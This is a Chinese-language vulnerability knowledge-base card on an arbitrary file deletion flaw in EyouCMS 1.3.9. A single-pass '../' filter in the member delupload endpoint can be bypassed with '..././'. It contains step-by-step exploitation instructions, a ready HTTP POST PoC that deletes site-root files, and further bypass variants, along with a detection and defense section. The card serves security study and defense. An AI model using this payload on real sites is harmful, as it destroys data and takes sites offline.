---
id: web-generic-file-inclusion-eyoucms-uploadify-delupload-singlepass-dotdot-unlink
title: 易优CMS 会员 delupload 接口 filename 单次 str_replace 绕过：..././ 还原 ../ 删除站点任意文件
type: scenario
domain: web
path: web/generic/file-inclusion
technique: eyoucms-uploadify-delupload-singlepass-dotdot-unlink
tags:
- php
- cms
- eyoucms
- arbitrary-file-delete
- path-traversal
- filter-bypass
- unlink
- member
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: EyouCMS V1.3.9 UTF8 SP2（原文标题标注）
verification:
  verified_by: V1261
  verified_at: '2026-12-14T17:15:32+08:00'
  notes: 已对照原文核对：application/user/controller/Uploadify.php 第 66 行 delupload() 的 str_replace('../','') 单次非递归替换、..././ 过滤后还原 ../、需会员登录且 filename 中 users_id 段与 Cookie 对应、POST action=del&filename=xxx/xxx/4/..././..././..././favicon.ico 删除站点根目录文件，卡内原理/触发条件/PoC 一致；版本按原文标题标注 EyouCMS V1.3.9 UTF8 SP2 保留。未验证点：未复现 PoC。frontmatter 无 sources/source_url。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-eyoucms-uploadify-delupload-singlepass-dotdot-unlink/
draft: false
kb_aliases:
- 易优CMS 任意文件删除
- Uploadify delupload
- str_replace ../ 单次替换绕过
- '..././ 还原 ../'
- 会员删除站点文件
- EyouCMS arbitrary file delete
---

## 一句话结论

易优CMS 1.3.9 的会员上传控制器 `application/user/controller/Uploadify.php` 中 `delupload()` 用 `str_replace('../','',$filename)` 单次替换过滤文件名，攻击者任意注册会员后提交 `filename=xxx/xxx/<users_id>/..././..././..././favicon.ico`，过滤后变为 `xxx/xxx/<users_id>/../../../favicon.ico`，`unlink` 即可删除站点根目录下的任意文件（原文演示删除 favicon.ico）。

## 原理

- **单次非递归替换**：`str_replace('../','',$filename)` 只做一遍非重叠替换；`..././` 中从第 2 个字符起正好包含一个 `../` 子串，被删掉后剩下 `../`，即一次 `..././` 等价于一个 `../`。重复三次即还原 `../../../`，从而向上穿越三级目录到达站点根目录。
- **过滤后路径才被拼接**：控制器把过滤后的 `filename` 直接交给删除逻辑（相对上传目录），没有再做 `realpath`/前缀白名单校验，因此穿越生效。
- **会员即可触发**：入口在 `m=user&c=uploadify&a=delupload`，属于会员中心功能，任意注册用户即可访问；`filename` 中的用户目录段（原文 `xxx/xxx/4`）需要与 Cookie 中的 `users_id` 对应，保证路径拼接后起点正确。
- **为什么危害成立**：`unlink` 以 Web 进程权限执行，可删除站点根目录下可写的文件（favicon.ico、install.lock、配置/缓存、其他用户上传文件等），造成拒绝服务或为后续重装/覆盖类攻击清障。

## 触发条件

- 目标为存在该缺陷版本的易优CMS（原文标注 V1.3.9 UTF8 SP2），且会员注册/登录开放。
- `/index.php?m=user&c=uploadify&a=delupload` 可访问，`filename` 参数进入 `str_replace` 后直接用于删除。
- 攻击者拥有任意会员账号（可自行注册），并能控制 `users_id` 对应的路径段。

## 利用步骤

1. 注册并登录会员，获取 Cookie（含 `users_id` 与 `PHPSESSID`）。
2. 构造 `filename`：`<上传目录前缀>/<users_id>/` + 三个 `..././` + 目标文件相对站点根目录的路径，例如 `xxx/xxx/4/..././..././..././favicon.ico`。
3. POST 到 `/?m=user&c=uploadify&a=delupload`，body 为 `action=del&filename=<上述值>`，带上会员 Cookie。
4. 请求返回后访问目标文件确认已被删除（如 favicon.ico 404）。

## PoC

```http
POST /eyoucms/?m=user&c=uploadify&a=delupload HTTP/1.1
Host: <target>
Cookie: home_lang=cn; users_id=4; PHPSESSID=<session>; admin_lang=cn
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Content-Length: 53

action=del&filename=xxx/xxx/4/..././..././..././favicon.ico
```

过滤后实际删除路径为 `xxx/xxx/4/../../../favicon.ico`（相对上传根目录），即站点根目录的 `favicon.ico`。

## 变体与关联

- 同类单次替换绕过还有双写形式 `.../...//`（过滤后还原 `../`），见 [[web-generic-file-inclusion-singlepass-dotdot-replace-doublewrite-deldir]]。
- 易优CMS 另一处任意文件删除在用户头像接口（`edit_users_head_pic` 的 `filename` 二次删除），见 [[web-generic-file-inclusion-eyoucms-user-avatar-filename-second-order-unlink]]；与本卡端点、触发方式不同。
- 若过滤改为循环替换或正则，可尝试编码、大小写、`....//` 等其他穿越变体，以实际代码为准。

## 检测与防御

- 删除前对路径做 `realpath` 并校验必须位于当前用户上传目录内，拒绝任何 `..` 段（按路径段解析，而不是字符串替换）。
- `users_id` 以服务端会话为准，不要仅信任 Cookie 中的数值拼接路径。
- 对删除操作做权限校验、白名单扩展名与操作审计；敏感文件（install.lock、配置）移出可写目录。
- 检测：会员接口 `delupload` 的 `filename` 含 `..././`、`../`、多级目录跳转；短时间内大量删除请求。
